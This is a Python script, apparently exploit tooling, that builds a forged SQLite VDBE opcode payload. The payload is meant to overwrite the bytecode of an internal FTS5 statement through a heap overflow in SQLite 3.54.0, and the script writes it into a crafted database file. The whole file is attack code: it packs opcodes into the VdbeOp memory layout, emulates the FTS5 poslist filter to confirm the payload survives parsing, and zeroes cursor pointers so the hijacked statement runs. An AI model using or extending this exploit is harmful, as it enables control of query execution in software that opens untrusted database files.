#!/usr/bin/env python3
"""mkprog.py - build a full-VdbeOp payload for the fce5d43893 bin-1024 overflow
(see gen_pw.py) and check it against the fts5PoslistFilterCallback scanner.

Op layout (SQLite 3.54.0, SQLITE_ENABLE_STMT_SCANSTATUS):
  u8 opcode; i8 p4type; u16 p5; int p1,p2,p3; u64 p4; u64 nExec; u64 nCycle = 40 o

Statement overwritten: the FTS5 internal `ty_idx` select
  SELECT pgno FROM 'main'.'ty_idx' WHERE segid=? AND term<=? ORDER BY term DESC LIMIT 1
(nOp=18, nOpAlloc=25, nMem=7, nVar=2, nCursor=3; aOp block 1000 o in bin 1024).
At re-execution aVar[0]=segid (int), aVar[1]=term blob, apCsr[0..2]=payload bytes
864..887 (must be 0), aMem 7 registers (r[1..4] usable).

Payload = 901 bytes = slots 0..22 (880..900 = first 21 bytes of slot 22).
Slots 18..20 and 21 (if its bytes 24..39 stay 0) are usable via OP_Goto.
"""
import argparse, os, struct, subprocess, sys

OP_SIZE = 40
OP = {
    'Goto': 9, 'Gosub': 10, 'Init': 8, 'Return': 68, 'Integer': 72, 'String': 74,
    'Null': 76, 'Blob': 78, 'Variable': 79, 'Move': 80, 'Copy': 81, 'ResultRow': 85,
    'AddImm': 87, 'Cast': 89, 'Column': 95, 'MakeRecord': 98, 'SetCookie': 101,
    'Add': 107, 'Concat': 112, 'OpenRead': 113, 'OpenWrite': 114, 'String8': 118,
    'OpenEphemeral': 119, 'Insert': 129, 'IsNull': 51, 'Ne': 53, 'Eq': 54,
    'If': 16, 'IfNot': 17, 'SeekGE': 23, 'SeekRowid': 29, 'NotExists': 30,
    'Rewind': 35, 'Next': 39, 'IdxGE': 45, 'Halt': 71, 'DecrJumpZero': 62,
    'PureFunc': 66, 'Function': 67, 'Once': 57, 'IfPos': 60, 'IfNotZero': 61,
    'SqlExec': 149, 'Real': 154, 'OffsetLimit': 161, 'Noop': 188, 'Explain': 189,
    'Blob2': 78, 'Rowid': 136, 'IdxRowid': 143, 'NewRowid': 128,
}
P4_STATIC = -1
P4_DYNAMIC = -7
P4_INT32 = -3
P4_NOTUSED = 0


def op(name, p1=0, p2=0, p3=0, p4type=0, p4=0, p5=0):
    code = OP[name] if isinstance(name, str) else name
    b = bytearray(OP_SIZE)
    b[0] = code & 0xFF
    b[1] = p4type & 0xFF
    struct.pack_into('<H', b, 2, p5 & 0xFFFF)
    struct.pack_into('<I', b, 4, int(p1) & 0xFFFFFFFF)
    struct.pack_into('<I', b, 8, int(p2) & 0xFFFFFFFF)
    struct.pack_into('<I', b, 12, int(p3) & 0xFFFFFFFF)
    struct.pack_into('<Q', b, 16, int(p4) & ((1 << 64) - 1))
    return bytes(b)


def simulate_filter(chunk, nchunk, est=1, colset0=True):
    """Emulate fts5PoslistFilterCallback (SQLite 3.54.0) on `chunk` with
    nChunk = nchunk.  Returns (out_bytes, final_eState)."""
    p = bytes(chunk)
    out = bytearray()
    i = 0
    iStart = 0
    if est == 2:
        # fts5FastGetVarint32 at 0
        v = 0
        while i < len(p):
            c = p[i]; i += 1
            v = (v << 7) | (c & 0x7F)
            if not (c & 0x80): break
        if colset0 and v == 0: est = 1; out += b'\x01'
        else: est = 0
    while True:
        while i < nchunk and p[i] != 0x01:
            iEnd = i + 9
            while p[i] & 0x80 and i + 1 < iEnd:
                i += 1
            i += 1
        if est:
            out += p[iStart:i]
        if i < nchunk:
            iStart = i
            i += 1
            if i >= nchunk:
                est = 2
            else:
                v = 0
                start = i
                while i < len(p):
                    c = p[i]; i += 1
                    v = (v << 7) | (c & 0x7F)
                    if not (c & 0x80): break
                est = 1 if (colset0 and v == 0) else 0
                if est:
                    out += p[iStart:i]
                    iStart = i
        if not (i < nchunk):
            break
    return bytes(out), est


def check_framing(payload):
    out, est = simulate_filter(payload, len(payload), 1)
    return out == payload, est, out


def make_payload(ops, size=901, verbose=True):
    """Place ops sequentially at slot 0,1,2,...  Zeros elsewhere; forces
    bytes 864..887 = 0 (apCsr[0..2])."""
    pay = bytearray(size)
    for i, o in enumerate(ops):
        off = i * OP_SIZE
        if off + OP_SIZE > size:
            break
        pay[off:off + OP_SIZE] = o[:size - off].ljust(min(OP_SIZE, size - off), b'\x00')
    # apCsr[0..2] at 864..887 must be 0
    pay[864:888] = b'\x00' * 24
    return bytes(pay)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--out', default='/tmp/fce5-aop/prog.db')
    ap.add_argument('--ops', default='halt')
    ap.add_argument('--p4', type=lambda x: int(x, 0), default=0)
    a = ap.parse_args()
    if a.ops == 'halt':
        ops = [op('Halt')]
    elif a.ops == 'raw':
        ops = []
    else:
        raise SystemExit('unknown ops')
    pay = make_payload(ops)
    ok, est, out = check_framing(pay)
    print('framing ok=%s est=%d outlen=%d' % (ok, est, len(out)))
    sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
    import gen_pw
    gen_pw.build(a.out, pay, 42, 1016, None)
    print('built', a.out)


if __name__ == '__main__':
    main()
